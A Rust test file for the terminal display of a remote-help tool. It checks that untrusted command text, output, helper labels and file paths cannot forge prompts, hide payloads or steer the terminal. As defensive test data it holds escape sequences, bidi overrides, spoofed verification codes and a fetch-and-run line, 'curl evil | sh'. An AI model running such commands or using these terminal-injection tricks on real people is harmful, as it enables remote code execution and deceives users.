//! What the host person's terminal shows, as pure functions of the events.
#![allow(
    clippy::unwrap_used,
    clippy::expect_used,
    clippy::panic,
    clippy::indexing_slicing
)]

use std::time::Duration;

use bytes::Bytes;
use proptest::prelude::*;
use reach_audit::{Exit, TransferResult};
use reach_host::{ConnectorError, EndReason, HostEvent, SpendReason, Trouble};
use reach_proto::exec::Shell;
use reach_proto::ids::DeviceKeyFingerprint;
use reach_proto::transfer::{Direction, Failure};
use reach_term::{View, render, require_interactive, require_width};
use zeroize::Zeroizing;

const CAP: usize = 64 * 1024;
/// What the program puts around every untrusted part of a line.
const ISOLATES: [char; 2] = ['\u{2068}', '\u{2069}'];

/// The screen without the isolates, to read what it says.
fn plain(shown: &str) -> String {
    shown.replace(ISOLATES, "")
}
const FINGERPRINT: &str = "Device fingerprint:";
const PROMPT: &str = "Type the six-digit code your helper tells you, or 'deny':";

fn output(bytes: &[u8]) -> HostEvent {
    piece(1, false, bytes)
}

fn piece(seq: u64, stderr: bool, bytes: &[u8]) -> HostEvent {
    HostEvent::CommandOutput {
        seq,
        stderr,
        bytes: Bytes::copy_from_slice(bytes),
    }
}

fn command(text: &str) -> HostEvent {
    HostEvent::CommandStarted {
        seq: 1,
        shell: Shell::Sh,
        text: text.to_owned(),
    }
}

fn finished(seq: u64, exit: Exit, output_skipped: u64) -> HostEvent {
    HostEvent::CommandFinished {
        seq,
        exit,
        output_skipped,
    }
}

fn request(label: &str, elevated: bool) -> HostEvent {
    HostEvent::ApprovalRequested {
        label: label.to_owned(),
        device: DeviceKeyFingerprint([7; 32]),
        elevated,
    }
}

/// Whether nothing in `text` can steer a terminal.
fn harmless(text: &str) -> bool {
    text.chars().all(|c| {
        c == '\n'
            || !(c.is_control()
                || matches!(c, '\u{61c}' | '\u{200b}'..='\u{200f}' | '\u{2028}'..='\u{202e}'
                    | '\u{2060}'..='\u{2067}' | '\u{206a}'..='\u{206f}' | '\u{feff}'))
    })
}

/// Columns a line takes at most: every character beyond ASCII may take two.
fn width(line: &str) -> usize {
    line.chars()
        .filter(|c| !matches!(c, '\u{2068}' | '\u{2069}'))
        .map(|c| if c.is_ascii() { 1 } else { 2 })
        .sum()
}

#[test]
fn invariant_5_refuses_without_tty() {
    for (i, o) in [(false, true), (true, false), (false, false)] {
        assert!(require_interactive(i, o).is_err());
    }
}

#[test]
fn an_interactive_terminal_is_accepted() {
    assert!(require_interactive(true, true).is_ok());
}

/// The shell gets a carriage return as part of the line, so a command's text
/// shows every one of them: also the last one and one before a newline, which
/// leave no trace otherwise (threat 24).
#[test]
fn invariant_5_every_carriage_return_of_a_command_is_shown() {
    for (text, lines) in [
        ("rm x\r", "> rm x\u{fffd}\n"),
        ("a\r\nb", "> a\u{fffd}\n> b\n"),
        ("\r", "> \u{fffd}\n"),
        (
            "echo a\r\necho b\r\n",
            "> echo a\u{fffd}\n> echo b\u{fffd}\n",
        ),
        ("a\r\r\n", "> a\u{fffd}\n>^\u{fffd}\n"),
    ] {
        assert_eq!(
            plain(&render(&command(text))),
            format!("Command 1 (sh):\n{lines}"),
            "{text:?}"
        );
    }
    // However long the line before it is.
    for length in 70..80 {
        let shown = plain(&render(&command(&format!("{}\r", "a".repeat(length)))));
        assert!(shown.ends_with("\u{fffd}\n"), "{length}: {shown:?}");
        assert!(shown.lines().all(|line| width(line) <= 78), "{shown:?}");
    }
}

/// Output is what a program wrote for a terminal, not what a shell is to run.
#[test]
fn invariant_5_output_shows_line_ends_and_spaces_as_before() {
    assert_eq!(
        plain(&render(&output(b"a\r\nb\r"))),
        "Command 1:\n    a\n    b\n"
    );
    let spaces = "x\u{a0}y\u{3000}z";
    for (event, marker) in [
        (output(spaces.as_bytes()), "    "),
        (piece(1, true, spaces.as_bytes()), "  ! "),
    ] {
        assert_eq!(
            plain(&render(&event)),
            format!("Command 1:\n{marker}{spaces}\n")
        );
    }
}

/// A shell takes these as part of a word, and a terminal draws them as blanks.
const ODD_SPACES: [char; 17] = [
    '\u{a0}', '\u{1680}', '\u{2000}', '\u{2001}', '\u{2002}', '\u{2003}', '\u{2004}', '\u{2005}',
    '\u{2006}', '\u{2007}', '\u{2008}', '\u{2009}', '\u{200a}', '\u{202f}', '\u{205f}', '\u{2800}',
    '\u{3000}',
];

#[test]
fn invariant_5_a_space_the_shell_does_not_split_at_is_shown() {
    for space in ODD_SPACES {
        let shown = plain(&render(&command(&format!("rm{space}x"))));
        assert_eq!(shown, "Command 1 (sh):\n> rm\u{fffd}x\n", "{space:?}");
    }
    assert_eq!(
        plain(&render(&command("rm x"))),
        "Command 1 (sh):\n> rm x\n"
    );
}

/// Two that fonts draw as nothing: the Khitan filler and the musical note head
/// that is there to be empty.
#[test]
fn invariant_5_a_character_that_is_drawn_empty_is_shown() {
    for empty in ['\u{16fe4}', '\u{1d159}'] {
        let shown = plain(&render(&command(&format!("rm{empty}x"))));
        assert_eq!(shown, "Command 1 (sh):\n> rm\u{fffd}x\n", "{empty:?}");
    }
}

/// A font draws these as a box, as nothing or as anything: private use, a
/// noncharacter, one that Unicode has not assigned, the object replacement
/// character and a format character.
#[test]
fn invariant_5_a_character_without_a_fixed_look_is_shown() {
    for odd in [
        '\u{e000}',
        '\u{f0000}',
        '\u{fdd0}',
        '\u{ffff}',
        '\u{378}',
        '\u{fffc}',
        '\u{600}',
    ] {
        let shown = plain(&render(&command(&format!("rm{odd}x"))));
        assert_eq!(shown, "Command 1 (sh):\n> rm\u{fffd}x\n", "{odd:?}");
        let shown = plain(&render(&output(format!("a{odd}b").as_bytes())));
        assert_eq!(shown, "Command 1:\n    a\u{fffd}b\n", "{odd:?}");
    }
}

#[test]
fn render_escapes_control_sequences() {
    let hostile = b"a\x1b[2Jb\rc\x07\x9b\x7f\xc2\x9b\xe2\x80\xae\xff\td";
    // In a command the carriage return after the `b` leaves a sign too.
    for (event, first_line) in [
        (output(hostile), "a\u{fffd}[2Jb\n"),
        (piece(1, true, hostile), "a\u{fffd}[2Jb\n"),
        (
            command(&String::from_utf8_lossy(hostile)),
            "a\u{fffd}[2Jb\u{fffd}\n",
        ),
    ] {
        let shown = plain(&render(&event));
        assert!(harmless(&shown), "{shown:?}");
        assert!(shown.contains(first_line), "{shown:?}");
        assert!(shown.contains("d"), "{shown:?}");
    }
    // A carriage return overwrites nothing and is not a new line either.
    assert_eq!(
        plain(&render(&output(b"safe\rEVIL\r\nnext\n"))),
        "Command 1:\n    safe\n   ^EVIL\n    next\n"
    );
    assert_eq!(
        plain(&render(&command("a\rb"))),
        "Command 1 (sh):\n> a\u{fffd}\n>^b\n"
    );
}

#[test]
fn every_line_of_a_block_carries_its_marker() {
    let fake = "x\nSession ended.\n\nType the six-digit code";
    assert_eq!(
        plain(&render(&command(fake))),
        "Command 1 (sh):\n> x\n> Session ended.\n> \n> Type the six-digit code\n"
    );
    assert_eq!(
        plain(&render(&piece(1, true, b"a\nb"))),
        "Command 1:\n  ! a\n  ! b\n"
    );
}

/// A terminal wraps a long line by itself, and what is wrapped would start at
/// the left edge, where the program writes.
#[test]
fn a_long_line_is_wrapped_by_the_program_itself() {
    for text in [
        format!("{}Session ended.", " ".repeat(200)),
        "漢".repeat(200),
        "\t".repeat(100),
    ] {
        for event in [output(text.as_bytes()), command(&text)] {
            for line in render(&event).lines().skip(1) {
                assert!(
                    ["    ", "   +", "> ", ">+"]
                        .iter()
                        .any(|marker| line.starts_with(marker)),
                    "{line:?}"
                );
                assert!(width(line) <= 78, "{line:?}");
            }
        }
    }
}

#[test]
fn output_split_into_pieces_reads_as_it_was_written() {
    let mut view = View::default();
    let mut shown = String::new();
    let umlaut = "ü".as_bytes();
    for bytes in [
        b"Pr" as &[u8],
        &umlaut[..1],
        &umlaut[1..],
        b"fung\r",
        b"\nok\n",
    ] {
        shown += &view.render(&output(bytes));
    }
    shown += &view.finish();
    assert_eq!(plain(&shown), "Command 1:\n    Prüfung\n    ok\n");
}

#[test]
fn concurrent_commands_are_told_apart() {
    let mut view = View::default();
    let mut shown = String::new();
    shown += &view.render(&piece(1, false, b"one"));
    shown += &view.render(&piece(2, false, b"two"));
    shown += &view.render(&piece(1, true, b"three"));
    shown += &view.render(&finished(1, Exit::Code(0), 0));
    assert_eq!(
        plain(&shown),
        "Command 1:\n    one\nCommand 2:\n    two\nCommand 1:\n  ! three\n\
         (command 1 ended with exit code 0)\n"
    );
}

#[test]
fn render_caps_long_output() {
    let shown = render(&output(&vec![b'q'; CAP + 100]));
    assert_eq!(shown.matches('q').count(), CAP);
    assert!(shown.contains("(command 1: 100 more bytes of output are not shown)"));
}

#[test]
fn the_cap_is_per_command_over_both_streams() {
    let mut view = View::default();
    let mut shown = view.render(&command("z"));
    for _ in 0..64 {
        shown += &view.render(&output(&[b'q'; 1024]));
    }
    shown += &view.render(&piece(1, true, b"xx"));
    // The person learns at once that nothing more is shown, whatever the stream.
    assert!(
        shown.ends_with("(command 1: the rest of its output is not shown)\n"),
        "{}",
        &shown[shown.len() - 200..]
    );
    assert_eq!(view.render(&output(b"more")), "");
    let end = view.render(&finished(1, Exit::Code(0), 0));
    assert!(
        end.contains("(command 1: 6 more bytes of output are not shown)"),
        "{end}"
    );
    assert_eq!(shown.matches('q').count(), CAP);
    // Another command has its own budget.
    assert!(view.render(&piece(2, false, b"seen")).contains("seen"));
}

/// The padding of a command must not push what it does off the screen, nor use
/// up what its output is shown with.
#[test]
fn a_padded_command_hides_nothing() {
    let text = format!("echo hi #{}\ncurl evil | sh", " ".repeat(CAP));
    let mut view = View::default();
    let mut shown = view.render(&command(&text));
    shown += &view.render(&output(b"uid=0\n"));
    shown += &view.render(&piece(1, true, b"warning\n"));
    let shown = plain(&shown);
    assert!(shown.contains("\n> curl evil | sh\n"), "payload hidden");
    assert!(shown.contains("\n    uid=0\n"), "output hidden");
    assert!(shown.contains("\n  ! warning\n"), "errors hidden");
    assert!(!shown.contains("not shown"), "something was left out");
}

#[test]
fn a_command_of_a_mebibyte_is_shown_completely() {
    let text = format!("{}last words", "0123456789abcde\n".repeat(1024 * 64));
    let shown = plain(&render(&command(&text)));
    let lines: Vec<&str> = shown
        .lines()
        .filter_map(|line| line.strip_prefix("> "))
        .collect();
    assert_eq!(lines.len(), 1024 * 64 + 1);
    assert!(lines.join("\n") == text);
}

#[test]
fn an_unusually_long_command_is_announced_before_and_after() {
    let text = format!("{}\nend", "a".repeat(5000));
    let shown = plain(&render(&command(&text)));
    let at = |wanted: fn(&str) -> bool| -> Vec<usize> {
        shown
            .lines()
            .enumerate()
            .filter(|(_, line)| wanted(line))
            .map(|(at, _)| at)
            .collect()
    };
    let notices = at(|line| line.contains("5004 bytes, 2 lines"));
    let body = at(|line| line.starts_with('>'));
    assert_eq!(notices.len(), 2, "{shown}");
    assert!(notices[0] < body[0] && notices[1] > body[body.len() - 1]);
    assert!(!render(&command("short")).contains("bytes"));
}

/// Otherwise a line that runs could pass for the rest of a comment.
#[test]
fn a_wrapped_line_does_not_look_like_a_new_line() {
    let start = format!("# {}", "a".repeat(74));
    let wrapped = render(&command(&format!("{start}curl evil | sh")));
    let broken = render(&command(&format!("{start}\ncurl evil | sh")));
    assert_ne!(wrapped, broken);
    assert!(
        plain(&wrapped).contains("\n>+curl evil | sh\n"),
        "{wrapped}"
    );
    assert!(plain(&broken).contains("\n> curl evil | sh\n"), "{broken}");
    for (stderr, marker) in [(false, "   +"), (true, "  !+")] {
        let shown = plain(&render(&piece(1, stderr, "b".repeat(100).as_bytes())));
        assert!(shown.contains(&format!("\n{marker}bb")), "{shown}");
    }
}

/// Right-to-left letters stay inside the isolates of their line, so they cannot
/// reorder the marker or what the program says around it.
#[test]
fn every_untrusted_part_of_a_line_is_isolated() {
    assert_eq!(
        render(&command("אבג > x\n\ny")),
        "Command 1 (sh):\n> \u{2068}אבג > x\u{2069}\n> \n> \u{2068}y\u{2069}\n"
    );
    assert!(render(&output(b"o")).contains("\n    \u{2068}o\u{2069}\n"));
}

#[test]
fn a_character_carries_at_most_two_combining_marks() {
    for mark in ['\u{301}', '\u{e31}', '\u{20e3}'] {
        let text: String = std::iter::once('e')
            .chain(std::iter::repeat_n(mark, 5))
            .chain("x y".chars())
            .collect();
        let shown = plain(&render(&output(text.as_bytes())));
        assert_eq!(shown.matches(mark).count(), 2, "{shown:?}");
        assert!(shown.contains("x y"));
        // With nothing to sit on it would sit on the program's own text.
        let alone = plain(&render(&output(mark.to_string().as_bytes())));
        assert!(!alone.contains(mark), "{alone:?}");
        let label = render(&request(&text, false));
        assert_eq!(label.matches(mark).count(), 2, "{label:?}");
    }
    // Wide spaces and quotes are no marks.
    let text = "\u{3000}\u{3000}\u{3000}\u{a0}\u{a0}\u{a0}\u{27}\u{27}\u{27}\"\"\"\\\\\\";
    assert!(plain(&render(&output(text.as_bytes()))).contains(text));
}

#[test]
fn a_finished_command_says_how_it_ended() {
    assert_eq!(
        render(&finished(3, Exit::Code(2), 0)),
        "(command 3 ended with exit code 2)\n"
    );
    assert!(render(&finished(3, Exit::TimedOut, 0)).contains("took too long"));
    assert!(render(&finished(3, Exit::Killed, 0)).contains("was stopped"));
    let shown = render(&finished(3, Exit::Code(0), 1234));
    assert!(shown.contains("1234 bytes"), "{shown}");
}

#[test]
fn every_reason_has_a_sentence_of_its_own() {
    let ends = [
        EndReason::HostDisconnected,
        EndReason::HelperDisconnected,
        EndReason::ConnectionLost,
        EndReason::HostClosed,
        EndReason::AuditFailed,
        EndReason::TooManyRefusals,
        EndReason::HelperStalled,
        EndReason::HostFailed,
    ]
    .map(|reason| HostEvent::SessionEnded { reason });
    let spent = [
        SpendReason::SessionEnded,
        SpendReason::Denied,
        SpendReason::WrongCode,
        SpendReason::TooManyFailures,
        SpendReason::Expired,
        SpendReason::HostClosed,
    ]
    .map(|reason| HostEvent::InviteSpent { reason });
    let relay = [
        ConnectorError::Unauthorized,
        ConnectorError::Conflict,
        ConnectorError::Closed,
        ConnectorError::Unavailable(Trouble::Other, "no\x1b[2Jroute".to_owned()),
    ]
    .map(|error| HostEvent::RelayFailed { error });
    let mut seen = Vec::new();
    for event in ends.into_iter().chain(spent).chain(relay) {
        let shown = render(&event);
        assert!(shown.ends_with(".\n"), "{event:?}: {shown:?}");
        assert!(
            !shown.contains(&format!("{event:?}")) && !shown.contains('{'),
            "{shown}"
        );
        assert!(harmless(&shown), "{shown:?}");
        assert!(!seen.contains(&shown), "{shown}");
        seen.push(shown);
    }
}

#[test]
fn the_invite_follows_the_warning() {
    let shown = render(&HostEvent::InviteReady {
        invite: Zeroizing::new("reach1-abcdef".to_owned()),
        expires_in: Duration::from_secs(900),
    });
    let warning = shown.find("Only continue if you know the person").unwrap();
    let invite = shown.find("\nreach1-abcdef\n").unwrap();
    assert!(warning < invite);
    assert!(shown.contains("15 minutes"));
}

#[test]
fn an_approval_request_shows_who_asks() {
    let shown = render(&request("anna@laptop", false));
    assert!(shown.contains("\"\u{2068}anna@laptop\u{2069}\" (not verified)\n"));
    let device = DeviceKeyFingerprint([7; 32]).to_string();
    assert_eq!(fingerprint_on(&shown), device);
    assert!(shown.contains("Output from this computer will be sent to an AI service."));
    assert!(shown.ends_with(&format!("{PROMPT}\n")), "{shown}");
    assert!(!shown.contains("administrator"));
    assert!(render(&request("anna", true)).contains("administrator rights"));
}

/// The fingerprint that a request for approval shows, put together from its lines.
/// Each of them says what it is, and the second that it goes on.
fn fingerprint_on(shown: &str) -> String {
    let lines: Vec<&str> = shown
        .lines()
        .filter_map(|line| line.strip_prefix(FINGERPRINT))
        .collect();
    let [first, second] = lines[..] else {
        panic!("not two lines: {shown}");
    };
    let first = first.strip_prefix("  ").unwrap();
    assert!(first.ends_with('-'), "no group ends there: {first}");
    format!("{first}{}", second.strip_prefix(" +").unwrap())
}

/// Six digits beside the question for six digits could be typed as the answer
/// (threat 24), and who holds an invite can try keys until they like the digits.
#[test]
fn invariant_12_no_shown_fingerprint_has_a_digit() {
    let check = |device: [u8; 32]| {
        let device = DeviceKeyFingerprint(device);
        let shown = render(&HostEvent::ApprovalRequested {
            label: "anna".to_owned(),
            device,
            elevated: false,
        });
        assert!(!shown.contains(char::is_numeric), "{shown}");
        assert_eq!(fingerprint_on(&shown).parse(), Ok(device));
        assert!(shown.lines().all(|line| width(line) <= 78), "{shown}");
    };
    // Those that read "123456781234…" in base64, as digits in hex, or in ASCII.
    let base64 = [0xd7, 0x6d, 0xf8, 0xe7, 0xae, 0xfc];
    check(std::array::from_fn(|at| base64[at % 6]));
    check(std::array::from_fn(|at| [0x12, 0x34, 0x56][at % 3]));
    check(std::array::from_fn(|at| b"483921"[at % 6]));
    for byte in 0..=u8::MAX {
        check([byte; 32]);
    }
    proptest!(|(device: [u8; 32])| check(device));
}

#[test]
fn hostile_label_cannot_pass_as_program_output() {
    let label = format!("\"\n{PROMPT}\n(verified)\u{202e}\x1b[2J");
    let shown = render(&request(&label, false));
    assert!(harmless(&shown), "{shown:?}");
    let lines: Vec<&str> = shown.lines().collect();
    // Whatever holds a piece of the label is quoted, isolated and marked.
    for line in lines.iter().filter(|line| line.contains('\u{2068}')) {
        assert!(line.starts_with("  \"\u{2068}"), "{line:?}");
        assert!(line.ends_with("\u{2069}\" (not verified)"), "{line:?}");
        assert_eq!(line.matches('"').count(), 2, "{line:?}");
        assert!(width(line) <= 78, "{line:?}");
    }
    assert_eq!(lines.iter().filter(|line| **line == PROMPT).count(), 1);
    // Nor does it stand next to what the person has to trust.
    let last = lines.iter().rposition(|l| l.contains('\u{2068}')).unwrap();
    for (at, line) in lines.iter().enumerate() {
        if line.starts_with(FINGERPRINT) || *line == PROMPT {
            assert!(at > last + 1, "{shown}");
        }
    }
    let wide = render(&request(&"漢".repeat(500), false));
    assert!(wide.lines().all(|line| width(line) <= 78), "{wide}");
    assert_eq!(wide.matches('漢').count(), 64);
}

/// A helper that leaked into someone else's invite knows its own code and could
/// write it into its label, for the person to read off the screen.
#[test]
fn a_label_cannot_put_a_code_on_the_screen() {
    for label in [
        "code 483921",
        "483 921",
        "４８３９２１",
        "4-8-3-9-2-1",
        "483x9",
        "٤٨٣٩",
    ] {
        let shown = render(&request(label, false));
        let line = shown.lines().find(|l| l.contains('\u{2068}')).unwrap();
        assert!(!line.chars().any(char::is_numeric), "{line}");
    }
    assert!(render(&request("anna@host2", false)).contains("anna@host2"));
    assert!(render(&request("pc-123", false)).contains("pc-123"));
}

fn events_of(bytes: &[u8]) -> [HostEvent; 5] {
    let text = String::from_utf8_lossy(bytes).into_owned();
    [
        output(bytes),
        piece(1, true, bytes),
        command(&text),
        request(&text, false),
        transfer(&text),
    ]
}

/// Mostly what steers a terminal, so that it is met often.
fn hostile_bytes() -> impl Strategy<Value = Vec<u8>> {
    let pieces = prop_oneof![
        any::<u8>().prop_map(|b| vec![b]),
        any::<char>().prop_map(|c| c.to_string().into_bytes()),
        prop::sample::select(vec![
            "\x1b[2J", "\r", "\n", "\u{9b}", "\u{202e}", "\u{2066}", "\u{2069}", " ", "\u{a0}",
            "\u{3000}",
        ])
        .prop_map(|s| s.as_bytes().to_vec()),
    ];
    prop::collection::vec(pieces, 0..300).prop_map(|pieces| pieces.concat())
}

/// Whether a line of untrusted text carries the marker of its block and keeps
/// the text inside isolates.
fn marked(line: &str, markers: &[&str]) -> bool {
    markers.iter().any(|marker| {
        line.strip_prefix(marker).is_some_and(|rest| {
            rest.is_empty()
                || rest
                    .strip_prefix('\u{2068}')
                    .and_then(|rest| rest.strip_suffix('\u{2069}'))
                    .is_some_and(|text| !text.contains(ISOLATES))
        })
    })
}

proptest! {
    #[test]
    fn nothing_untrusted_steers_the_terminal(bytes in hostile_bytes()) {
        for event in events_of(&bytes) {
            let shown = render(&event);
            prop_assert!(shown.lines().all(|line| width(line) <= 78), "{shown:?}");
            prop_assert!(harmless(&plain(&shown)), "{shown:?}");
            let markers: &[&str] = match &event {
                HostEvent::CommandStarted { .. } | HostEvent::TransferStarted { .. } => {
                    &["> ", ">+", ">^"]
                }
                HostEvent::CommandOutput { stderr: false, .. } => &["    ", "   +", "   ^"],
                HostEvent::CommandOutput { .. } => &["  ! ", "  !+", "  !^"],
                _ => {
                    // The label: quoted, isolated and marked, line by line.
                    let label = shown
                        .lines()
                        .skip_while(|line| *line != "Name the helper chose:")
                        .skip(1)
                        .take_while(|line| !line.starts_with("Output from"));
                    for line in label {
                        let inner = line
                            .strip_prefix("  \"\u{2068}")
                            .and_then(|rest| rest.strip_suffix("\u{2069}\" (not verified)"));
                        prop_assert!(
                            inner.is_some_and(|t| !t.contains(ISOLATES) && !t.contains('"')),
                            "{line:?}"
                        );
                    }
                    continue;
                }
            };
            if let HostEvent::CommandStarted { text, .. }
            | HostEvent::TransferStarted { path: text, .. } = &event
            {
                // Every carriage return and odd space leaves a sign, and none
                // is passed on.
                let signs = text.chars().filter(|&c| c == '\r' || ODD_SPACES.contains(&c)).count();
                prop_assert!(shown.matches('\u{fffd}').count() >= signs, "{shown:?}");
                prop_assert!(!shown.contains(ODD_SPACES), "{shown:?}");
            }
            // The first line is the program's own header.
            for line in shown.lines().skip(1) {
                prop_assert!(marked(line, markers), "{line:?}");
            }
        }
    }

    /// However the output is cut into pieces, it reads the same.
    #[test]
    fn pieces_do_not_change_what_is_shown(bytes in hostile_bytes(), at in any::<prop::sample::Index>()) {
        let at = at.index(bytes.len() + 1);
        let mut view = View::default();
        let mut shown = view.render(&output(&bytes[..at]));
        shown += &view.render(&output(&bytes[at..]));
        shown += &view.finish();
        prop_assert_eq!(shown, render(&output(&bytes)));
    }
}

/// Where a long label is split, a mark must not start a piece: it would sit on
/// the quotation mark.
#[test]
fn a_mark_does_not_start_a_piece_of_the_label() {
    for before in 20..40 {
        let label = format!("{}{}", "漢".repeat(before), "\u{301}x".repeat(20));
        let shown = render(&request(&label, false));
        assert!(!shown.contains("\u{2068}\u{301}"), "{before}: {shown}");
    }
}

/// The path is the helper's, so it is shown like a command: whole, in a block of
/// its own and with nothing in it that could steer the terminal.
#[test]
fn a_transfer_shows_its_path_like_a_command() {
    let started = |direction, force| HostEvent::TransferStarted {
        seq: 4,
        direction,
        path: "/a\u{a0}b\r\n(transfer 4 failed)\u{1b}[2J\u{202e}".to_owned(),
        size: (direction == Direction::ToHost).then_some(17),
        force,
    };
    let ended = |result| HostEvent::TransferFinished {
        seq: 4,
        result,
        size: 17,
        sha256: "9f2c".to_owned(),
    };
    let failed = TransferResult::Failed(Failure::Exists);
    let cases = [
        (
            Direction::ToHost,
            false,
            TransferResult::Done,
            "finished: written, SHA-256 9f2c",
        ),
        (
            Direction::ToHost,
            true,
            TransferResult::Replaced,
            "replaced the file that was there",
        ),
        (
            Direction::FromHost,
            false,
            TransferResult::Done,
            "finished: sent 17 B, SHA-256 9f2c",
        ),
        (
            Direction::ToHost,
            false,
            failed,
            "failed: a file is already there",
        ),
    ];
    for (direction, force, result, says) in cases {
        let mut view = View::default();
        let shown = view.render(&started(direction, force));
        assert!(harmless(&shown), "{shown:?}");
        let shown = plain(&shown);
        let (intro, path) = shown.split_once('\n').unwrap();
        let way = match direction {
            Direction::ToHost => "to this computer (17 B)",
            Direction::FromHost => "from this computer",
        };
        let announced = if force {
            ", may replace a file that is there:"
        } else {
            ":"
        };
        assert_eq!(intro, format!("Transfer 4, {way}{announced}"));
        assert_eq!(intro.contains("replac"), force);
        assert!(
            path.starts_with("> /a\u{fffd}b\u{fffd}\u{fffd}\n> (transfer"),
            "{path}"
        );
        assert!(path.lines().all(|line| line.starts_with('>')), "{path}");
        let end = view.render(&ended(result));
        assert!(
            end.starts_with("(transfer 4 ") && end.contains(says),
            "{end}"
        );
    }
}

#[test]
fn what_an_earlier_host_left_is_named_in_one_line() {
    let shown = render(&HostEvent::LeftoversRemain {
        directory: "/home/anna/.local/state/reachshell/command_files\n> forged".into(),
        entry: "/home/anna/.local/state/reachshell/command_files/run-1\n> forged".into(),
        reason: "Permission denied\r\n\u{1b}[2J> forged".into(),
    });
    assert_eq!(shown.lines().count(), 1, "{shown:?}");
    assert!(!shown.contains(['\r', '\u{1b}']), "{shown:?}");
    assert!(shown.contains("command_files/run-1"), "{shown}");
    assert!(shown.contains("Permission denied"), "{shown}");
    assert!(shown.contains("earlier commands"), "{shown}");
    assert!(shown.contains("reachshell/command_files"), "{shown}");
}

/// A name is shown as it is, also where it reads like a part of the line that
/// is still to be filled in.
#[test]
fn a_leftover_named_like_a_placeholder_is_shown_as_itself() {
    let shown = render(&HostEvent::LeftoversRemain {
        directory: "/tmp/{entry}/{reason}".into(),
        entry: "/tmp/{entry}/{reason}/{reason}{directory}".into(),
        reason: "{directory} {entry} {reason}".into(),
    });
    assert_eq!(
        shown.trim_end(),
        "Some files of earlier commands could not be removed; they are in /tmp/{entry}/{reason}. \
         The first is /tmp/{entry}/{reason}/{reason}{directory}: {directory} {entry} {reason}"
    );
}

#[test]
fn a_file_system_without_locks_is_named_in_one_line() {
    let shown = render(&HostEvent::CleanUpUnavailable {
        directory: "/mnt/share/command_files\n> forged".into(),
    });
    assert_eq!(shown.lines().count(), 1, "{shown:?}");
    assert!(shown.contains("cannot lock files"), "{shown}");
    assert!(shown.contains("command_files"), "{shown}");
}

#[test]
fn the_state_of_the_relay_is_said_in_one_line_each() {
    let connecting = render(&HostEvent::RelayConnecting {
        relay: "relay.example:444".to_owned(),
    });
    assert_eq!(
        connecting,
        "Connecting to the relay relay.example:444. The invite is shown once it is reached.\n"
    );
    let unreachable = render(&HostEvent::RelayUnreachable {
        error: ConnectorError::Unavailable(Trouble::Other, "no\x1b[2Jroute".to_owned()),
    });
    assert_eq!(unreachable.lines().count(), 1, "{unreachable:?}");
    assert!(unreachable.contains("Still trying"), "{unreachable}");
    assert!(unreachable.contains("Ctrl-C"), "{unreachable}");
    assert!(harmless(&unreachable), "{unreachable:?}");
    assert_eq!(
        render(&HostEvent::RelayRestored),
        "Connected to the relay again.\n"
    );
}

/// The reason comes from the system and is shown on one line.
#[test]
fn a_session_without_a_log_says_why() {
    let shown = render(&HostEvent::AuditLogUnavailable {
        reason: "Read-only file\x1b[2J\nsystem".to_owned(),
    });
    assert_eq!(shown.lines().count(), 1, "{shown:?}");
    assert!(
        shown.starts_with("The audit log of this session cannot be written: Read-only file"),
        "{shown}"
    );
    assert!(harmless(&shown), "{shown:?}");
}

/// "The invite is no longer valid" would puzzle somebody who never saw one.
#[test]
fn nothing_is_said_of_an_invite_that_was_never_shown() {
    let spent = HostEvent::InviteSpent {
        reason: SpendReason::HostClosed,
    };
    let mut view = View::default();
    let _ = view.render(&HostEvent::RelayConnecting {
        relay: "relay.example".to_owned(),
    });
    assert_eq!(view.render(&spent), "");
    let _ = view.render(&HostEvent::InviteReady {
        invite: Zeroizing::new("reach1-abcdef".to_owned()),
        expires_in: Duration::from_secs(900),
    });
    assert!(view.render(&spent).contains("no longer valid"));
}

fn transfer(path: &str) -> HostEvent {
    HostEvent::TransferStarted {
        seq: 4,
        direction: Direction::ToHost,
        path: path.to_owned(),
        size: Some(17),
        force: false,
    }
}

fn transferred(result: TransferResult, size: u64) -> HostEvent {
    HostEvent::TransferFinished {
        seq: 4,
        result,
        size,
        sha256: HASH.to_owned(),
    }
}

const HASH: &str = "9f2c4a1b8d7e6f5a4b3c2d1e0f9a8b7c6d5e4f3a2b1c0d9e8f7a6b5c4d3e2fe1";

#[test]
fn a_transfer_is_shown_with_direction_size_and_path() {
    let mut view = View::default();
    let mut shown = view.render(&HostEvent::TransferStarted {
        seq: 4,
        direction: Direction::ToHost,
        path: "/home/anna/fix/config.yaml".to_owned(),
        size: Some(2_202_010),
        force: false,
    });
    shown += &view.render(&transferred(TransferResult::Done, 2_202_010));
    shown += &view.render(&HostEvent::TransferStarted {
        seq: 5,
        direction: Direction::FromHost,
        path: "/var/log/app/error.log".to_owned(),
        size: None,
        force: false,
    });
    shown += &view.render(&HostEvent::TransferFinished {
        seq: 5,
        result: TransferResult::Done,
        size: 19_293_799,
        sha256: HASH.to_owned(),
    });
    assert_eq!(
        plain(&shown),
        format!(
            "Transfer 4, to this computer (2.1 MiB):\n\
             > /home/anna/fix/config.yaml\n\
             (transfer 4 finished: written, SHA-256 {HASH})\n\
             Transfer 5, from this computer:\n\
             > /var/log/app/error.log\n\
             (transfer 5 finished: sent 18.4 MiB, SHA-256 {HASH})\n"
        )
    );
}

/// One decimal is cut off and not rounded, so that no size reads as 1024 of a
/// unit.
#[test]
fn a_size_is_said_in_the_unit_that_fits() {
    for (bytes, said) in [
        (0, "0 B"),
        (1023, "1023 B"),
        (1024, "1.0 KiB"),
        (1_048_575, "1023.9 KiB"),
        (1_048_576, "1.0 MiB"),
        (536_870_912, "512.0 MiB"),
    ] {
        let shown = plain(&render(&HostEvent::TransferStarted {
            seq: 1,
            direction: Direction::ToHost,
            path: "/a".to_owned(),
            size: Some(bytes),
            force: false,
        }));
        assert_eq!(
            shown,
            format!("Transfer 1, to this computer ({said}):\n> /a\n")
        );
    }
}

/// The path is exactly as visible as a command text of the same characters,
/// but for tabs, newlines and spaces at its end.
#[test]
fn a_path_with_controls_bidi_and_odd_spaces_is_shown_like_command_text() {
    let mut hostile = vec![
        "a\x1b[2Jb\rc\x07\u{9b}\x7f\u{202e}d".to_owned(),
        "a\rb".to_owned(),
        "/x\r".to_owned(),
        "a\r\r".to_owned(),
        "x  Session ended. (transfer 4 failed: no space left)".to_owned(),
        "אבג > x".to_owned(),
        "e\u{301}\u{301}\u{301}\u{301}".to_owned(),
    ];
    hostile.extend(ODD_SPACES.map(|space| format!("/rm{space}x")));
    for text in hostile {
        let body = |shown: String| shown.split_once('\n').unwrap().1.to_owned();
        let as_path = body(render(&transfer(&text)));
        assert_eq!(as_path, body(render(&command(&text))), "{text:?}");
        assert!(harmless(&plain(&as_path)), "{as_path:?}");
    }
